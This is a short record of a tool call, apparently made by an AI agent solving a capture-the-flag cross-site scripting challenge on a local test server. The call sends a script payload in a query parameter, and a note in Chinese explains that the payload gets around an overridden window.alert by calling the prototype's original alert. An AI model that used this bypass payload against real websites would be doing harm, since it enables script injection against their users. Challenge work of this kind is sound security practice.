# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_reason":"通过 Window.prototype 上的原始 alert 绕过 window.alert 覆写","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"query":{"name":"\u003cscript\u003eObject.getOwnPropertyDescriptor(Window.prototype,'alert').value.call(window,'XSS')\u003c/script\u003e"},"regexp-match":"solution-text|Fail|Congrat|flag|instead of","url":"http://127.0.0.1:32848/page"},"identifier":"xss_proto_alert"}
```

